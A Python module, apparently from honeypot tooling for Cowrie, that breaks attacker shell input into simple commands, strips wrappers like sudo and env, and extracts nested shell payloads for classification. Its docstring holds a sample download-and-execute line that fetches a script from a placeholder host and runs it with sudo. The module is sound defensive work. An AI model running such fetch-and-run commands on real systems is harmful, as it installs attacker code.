"""Split an attacker's command line into the simple commands it contains.

    "cd /tmp && wget http://x/a.sh; sudo sh a.sh | tee log"
        -> ["cd /tmp", "wget http://x/a.sh", "sh a.sh", "tee log"]

Wrappers that only change *how* a command runs (sudo, nohup, busybox,
timeout, env VAR=x, ...) are stripped so the real command is classified.
Commands nested in `bash -c "..."`, $(...) and backticks are extracted too.

Standard library only: this module is also imported inside Cowrie.
"""

import re
import shlex

# Wrappers and how many following arguments each one consumes (besides flags).
WRAPPERS = {
    "sudo": 0,
    "nohup": 0,
    "busybox": 0,
    "exec": 0,
    "time": 0,
    "nice": 0,
    "ionice": 0,
    "setsid": 0,
    "timeout": 1,
    "stdbuf": 0,
    "env": 0,
}

SHELLS = {"sh", "bash", "dash", "zsh", "ash", "ksh"}

MAX_DEPTH = 4


def split_top_level(line):
    """Split on ; && || | & and newlines, ignoring separators inside quotes."""

    parts = []
    current = []
    quote = None
    i = 0

    while i < len(line):
        ch = line[i]

        if quote:
            current.append(ch)
            if ch == "\\" and quote == '"' and i + 1 < len(line):
                current.append(line[i + 1])
                i += 2
                continue
            if ch == quote:
                quote = None
            i += 1
            continue

        if ch in ("'", '"'):
            quote = ch
            current.append(ch)
            i += 1
            continue

        if ch == "\\" and i + 1 < len(line):
            current.append(line[i : i + 2])
            i += 2
            continue

        matched = None
        for sep in ("&&", "||", ";", "|", "&", "\n"):
            if line.startswith(sep, i):
                # "2>&1" and ">&" are redirections, not background operators.
                if sep == "&" and (
                    (i > 0 and line[i - 1] in "<>") or line.startswith("&>", i)
                ):
                    continue
                matched = sep
                break

        if matched:
            parts.append("".join(current))
            current = []
            i += len(matched)
            continue

        current.append(ch)
        i += 1

    parts.append("".join(current))
    return [p.strip() for p in parts if p.strip()]


def _extract_substitutions(text):
    """Return the commands inside $(...) and `...`."""

    found = re.findall(r"\$\(([^()]*)\)", text)
    found += re.findall(r"`([^`]*)`", text)
    return found


def _tokens(segment):
    try:
        return shlex.split(segment, posix=True)
    except ValueError:
        # Unbalanced quotes: fall back to whitespace splitting.
        return segment.split()


_ASSIGNMENT = re.compile(r"""^[A-Za-z_][A-Za-z0-9_]*=("[^"]*"|'[^']*'|\S*)\s*""")
_WORD = re.compile(r"^(\S+)\s*")


def strip_wrappers(segment):
    """Remove sudo/nohup/env/... prefixes. Returns the remaining command.

    Works on the raw text (not re-joined tokens) so quoting in the rest of
    the command is preserved, which `bash -c "..."` extraction relies on.
    """

    rest = segment.strip()
    # Subshell / group brackets: "(crontab -l; echo x)" -> "crontab -l"
    if rest[:1] in ("(", "{"):
        rest = rest.lstrip("({ ")
    while rest.endswith((")", "}")) and (
        rest.count(")") + rest.count("}") > rest.count("(") + rest.count("{")
    ):
        rest = rest[:-1].rstrip()

    while rest:
        assignment = _ASSIGNMENT.match(rest)
        if assignment:
            rest = rest[assignment.end():]
            continue

        word = _WORD.match(rest)
        head = word.group(1).rsplit("/", 1)[-1]  # /usr/bin/sudo -> sudo
        if head not in WRAPPERS:
            break
        rest = rest[word.end():]

        # Skip the wrapper's own options (sudo -u root, nice -n 10, ...)
        while rest.startswith("-"):
            word = _WORD.match(rest)
            option = word.group(1)
            rest = rest[word.end():]
            if head in ("sudo", "nice", "ionice") and option in ("-u", "-g", "-n", "-c") and rest:
                rest = rest[_WORD.match(rest).end():]

        for _ in range(WRAPPERS[head]):
            if rest:
                rest = rest[_WORD.match(rest).end():]

        if head == "env":
            while rest and _ASSIGNMENT.match(rest):
                rest = rest[_ASSIGNMENT.match(rest).end():]

    # Nothing left means the "wrapper" was the command itself: `sudo -l`,
    # `env`, or a bare assignment such as `HISTFILE=/dev/null`.
    return rest.strip() if rest.strip() else segment.strip()


def _shell_c_payload(segment):
    """For `bash -c "..."` return the inner script, else None."""

    tokens = _tokens(segment)
    if len(tokens) >= 3 and tokens[0].rsplit("/", 1)[-1] in SHELLS and tokens[1] == "-c":
        return tokens[2]
    return None


def parse_command(line, depth=0):
    """Return the list of simple commands found in an input line."""

    if not line or depth > MAX_DEPTH:
        return []

    results = []

    for raw in split_top_level(line):

        for inner in _extract_substitutions(raw):
            results.extend(parse_command(inner, depth + 1))

        segment = strip_wrappers(raw)
        if not segment or segment in ("(", ")", "{", "}"):
            continue

        payload = _shell_c_payload(segment)
        if payload is not None:
            results.extend(parse_command(payload, depth + 1))
            continue

        results.append(segment)

    return results


def command_name(segment):
    """First word of a simple command, without its path: /bin/ls -> ls."""

    tokens = _tokens(segment)
    return tokens[0].rsplit("/", 1)[-1] if tokens else ""


def command_args(segment):
    tokens = _tokens(segment)
    return tokens[1:]
